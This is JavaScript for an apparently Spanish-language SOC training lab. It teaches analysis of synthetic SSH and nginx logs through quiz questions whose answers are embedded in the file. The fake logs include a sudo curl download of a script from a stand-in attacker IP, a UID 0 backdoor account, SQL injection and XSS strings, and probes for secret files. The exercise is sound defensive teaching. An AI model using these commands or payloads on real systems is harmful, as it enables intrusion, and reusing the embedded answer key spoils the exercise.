/* Laboratorio: análisis de registros (SOC nivel 1) */
(function () {
  'use strict';
  const esc = CA.esc;
  // Registros sintéticos con IPs de documentación (RFC 5737) y privadas.
  const LOGS = {
    ssh: { nombre: 'auth.log — servidor SSH', texto: (() => {
      const L = [];
      for (let i = 0; i < 48; i++) L.push(`Mar 14 03:${String(10 + Math.floor(i / 2)).padStart(2, '0')}:${String((i * 7) % 60).padStart(2, '0')} web01 sshd[${4100 + i}]: Failed password for ${['root', 'admin', 'oracle', 'test', 'ubuntu', 'pi'][i % 6]} from ${i % 5 === 0 ? '192.0.2.77' : '203.0.113.45'} port ${50000 + i * 3} ssh2`);
      L.splice(10, 0, 'Mar 14 03:14:02 web01 sshd[4001]: Accepted publickey for ana from 10.0.20.15 port 51022 ssh2');
      L.push('Mar 14 03:36:41 web01 sshd[4190]: Accepted password for test from 203.0.113.45 port 50311 ssh2');
      L.push('Mar 14 03:37:02 web01 sudo:     test : TTY=pts/1 ; PWD=/home/test ; USER=root ; COMMAND=/usr/bin/curl -s http://203.0.113.45/x.sh');
      L.push('Mar 14 03:37:05 web01 useradd[4201]: new user: name=sysupdate, UID=0, GID=0, home=/root, shell=/bin/bash');
      return L.join('\n');
    })(), preguntas: [
      ['¿Qué IP hizo la mayor cantidad de intentos fallidos?', '203.0.113.45'],
      ['¿Con qué usuario logró entrar el atacante?', 'test'],
      ['¿Qué método de autenticación usó al entrar? (password o publickey)', 'password'],
      ['¿Qué usuario nuevo creó para persistir?', 'sysupdate'],
      ['¿Qué UID le dio? (número)', '0'],
    ], leccion: 'Fuerza bruta → acceso con una cuenta débil “test” → escalada con sudo → descarga de script → usuario con UID 0 para persistir. Defensa: deshabilitar contraseñas en SSH (solo llaves), fail2ban/CrowdSec, borrar cuentas de prueba, alertar sobre useradd con UID 0.' },
    web: { nombre: 'access.log — nginx', texto: [
      '198.51.100.7 - - [14/Mar/2026:10:01:12 +0000] "GET / HTTP/1.1" 200 5120 "-" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"',
      '198.51.100.7 - - [14/Mar/2026:10:01:13 +0000] "GET /css/app.css HTTP/1.1" 200 22011 "https://tienda.example/" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"',
      '192.0.2.200 - - [14/Mar/2026:10:02:01 +0000] "GET /.env HTTP/1.1" 404 153 "-" "python-requests/2.31"',
      '192.0.2.200 - - [14/Mar/2026:10:02:01 +0000] "GET /.git/config HTTP/1.1" 404 153 "-" "python-requests/2.31"',
      '192.0.2.200 - - [14/Mar/2026:10:02:02 +0000] "GET /wp-login.php HTTP/1.1" 404 153 "-" "python-requests/2.31"',
      '192.0.2.200 - - [14/Mar/2026:10:02:02 +0000] "GET /backup.zip HTTP/1.1" 200 48211934 "-" "python-requests/2.31"',
      '203.0.113.9 - - [14/Mar/2026:10:05:44 +0000] "GET /producto?id=12 HTTP/1.1" 200 3301 "-" "Mozilla/5.0 (X11; Linux x86_64)"',
      "203.0.113.9 - - [14/Mar/2026:10:05:51 +0000] \"GET /producto?id=12%27%20OR%20%271%27=%271 HTTP/1.1\" 500 512 \"-\" \"sqlmap/1.8\"",
      '203.0.113.9 - - [14/Mar/2026:10:05:52 +0000] "GET /producto?id=12%20UNION%20SELECT%20NULL-- HTTP/1.1" 500 512 "-" "sqlmap/1.8"',
      '203.0.113.9 - - [14/Mar/2026:10:05:58 +0000] "GET /buscar?q=%3Cscript%3Ealert(1)%3C/script%3E HTTP/1.1" 200 2890 "-" "sqlmap/1.8"',
      '198.51.100.7 - - [14/Mar/2026:10:06:30 +0000] "POST /carrito HTTP/1.1" 302 0 "https://tienda.example/producto?id=12" "Mozilla/5.0 (Windows NT 10.0; Win64; x64)"',
      '192.0.2.55 - - [14/Mar/2026:10:07:00 +0000] "GET /api/v1/usuarios/1001 HTTP/1.1" 200 412 "-" "curl/8.5.0"',
      '192.0.2.55 - - [14/Mar/2026:10:07:00 +0000] "GET /api/v1/usuarios/1002 HTTP/1.1" 200 398 "-" "curl/8.5.0"',
      '192.0.2.55 - - [14/Mar/2026:10:07:01 +0000] "GET /api/v1/usuarios/1003 HTTP/1.1" 200 421 "-" "curl/8.5.0"',
      '192.0.2.55 - - [14/Mar/2026:10:07:01 +0000] "GET /api/v1/usuarios/1004 HTTP/1.1" 200 405 "-" "curl/8.5.0"',
      '10.0.20.15 - - [14/Mar/2026:10:09:12 +0000] "GET /admin HTTP/1.1" 200 8812 "-" "Mozilla/5.0 (Macintosh)"',
    ].join('\n'), preguntas: [
      ['¿Qué archivo sensible se descargó con éxito (código 200)?', '/backup.zip'],
      ['¿Qué herramienta automatizada se ve probando inyección SQL? (nombre del User-Agent sin versión)', 'sqlmap'],
      ['¿Qué IP recorre IDs de usuarios uno por uno (posible IDOR/BOLA)?', '192.0.2.55'],
      ['¿Qué código HTTP devolvió el servidor a los intentos de inyección SQL?', '500'],
    ], leccion: 'Reconocimiento de rutas sensibles (/.env, /.git, backups), un respaldo expuesto en la raíz web, inyección SQL que provoca errores 500 (señal de consulta mal construida) y enumeración de una API sin control de autorización por objeto. Defensa: no dejar respaldos en la raíz web, consultas parametrizadas, autorización por objeto en la API, WAF y alertas por ráfagas de 404/500.' },
  };

  CA.lab('logs', {
    title: 'Analista de registros (SOC)', icon: '🕵️',
    desc: 'Lee registros reales de SSH y de un servidor web, filtra con expresiones, y responde qué pasó: quién atacó, cómo entró y qué dejó.',
    run(el) {
      el.innerHTML = `<div class="row"><select class="input" id="lg-s">${Object.entries(LOGS).map(([k, v]) => `<option value="${k}">${v.nombre}</option>`).join('')}</select>
        <input class="input mono" id="lg-f" style="flex:1" placeholder="Filtrar (expresión regular), p. ej.: Failed|Accepted   o   \\s(4|5)\\d\\d\\s" aria-label="Filtro">
        <label class="small"><input type="checkbox" id="lg-v"> invertir (-v)</label></div>
        <div class="out" id="lg-o" style="max-height:340px;font-size:.76rem"></div>
        <div class="row small muted" id="lg-stats"></div>
        <div class="panel"><h3 style="margin-top:0">Preguntas del caso</h3><div id="lg-q"></div></div>
        <div class="callout tip">Equivalentes en terminal: <code>grep -c "Failed password" auth.log</code>, <code>grep "Failed" auth.log | awk '{print $11}' | sort | uniq -c | sort -nr</code>, <code>awk '$9 ~ /^5/' access.log</code>. Practica con <code>labs/python/01_log_ssh.py</code> y con los <a href="#/lab/terminal">retos de la terminal</a>.</div>`;
      const $ = (s) => el.querySelector(s);
      let cur = 'ssh';
      const draw = () => {
        const L = LOGS[cur].texto.split('\n'); let re = null;
        try { re = $('#lg-f').value ? new RegExp($('#lg-f').value, 'i') : null; $('#lg-f').style.borderColor = ''; } catch { $('#lg-f').style.borderColor = 'var(--red)'; }
        const inv = $('#lg-v').checked, sel = re ? L.filter((l) => re.test(l) !== inv) : L;
        $('#lg-o').innerHTML = sel.map((l) => { let s = esc(l); if (re) s = s.replace(new RegExp(re.source, 'gi'), (m) => `<span style="color:#fde047">${m}</span>`); return s; }).join('\n') || '<span class="muted">Sin coincidencias</span>';
        const ips = {}; L.forEach((l) => { const m = l.match(/\b(\d{1,3}(?:\.\d{1,3}){3})\b/); if (m) ips[m[1]] = (ips[m[1]] || 0) + 1; });
        $('#lg-stats').innerHTML = `${sel.length}/${L.length} líneas · IPs más frecuentes: ` + Object.entries(ips).sort((a, b) => b[1] - a[1]).slice(0, 4).map(([ip, n]) => `<span class="tag mono">${ip} ×${n}</span>`).join(' ');
      };
      const drawQ = () => {
        const Q = LOGS[cur].preguntas;
        $('#lg-q').innerHTML = Q.map((q, i) => `<div class="row" style="margin:6px 0"><span style="flex:1 1 300px">${i + 1}. ${esc(q[0])}</span><input class="input mono" data-i="${i}" style="width:200px" aria-label="Respuesta ${i + 1}"><span data-r="${i}"></span></div>`).join('') + '<button class="btn primary small" id="lg-ok">Comprobar</button><div id="lg-fin"></div>';
        $('#lg-ok').onclick = () => {
          let ok = 0;
          Q.forEach((q, i) => { const v = el.querySelector(`input[data-i="${i}"]`).value.trim().toLowerCase(), good = v === q[1].toLowerCase(); if (good) ok++; el.querySelector(`[data-r="${i}"]`).innerHTML = good ? '<span class="ok-txt">✔</span>' : '<span class="bad-txt">✘</span>'; });
          $('#lg-fin').innerHTML = ok === Q.length ? `<div class="callout defensa"><b>Caso resuelto.</b> ${esc(LOGS[cur].leccion)}</div>` : `<p class="muted small">${ok}/${Q.length}. Usa el filtro: prueba con “Accepted”, “useradd”, “ 200 ”, “sqlmap” o “usuarios”.</p>`;
        };
      };
      $('#lg-s').onchange = (e) => { cur = e.target.value; $('#lg-f').value = ''; draw(); drawQ(); };
      $('#lg-f').oninput = draw; $('#lg-v').onchange = draw;
      draw(); drawQ();
    },
  });
})();
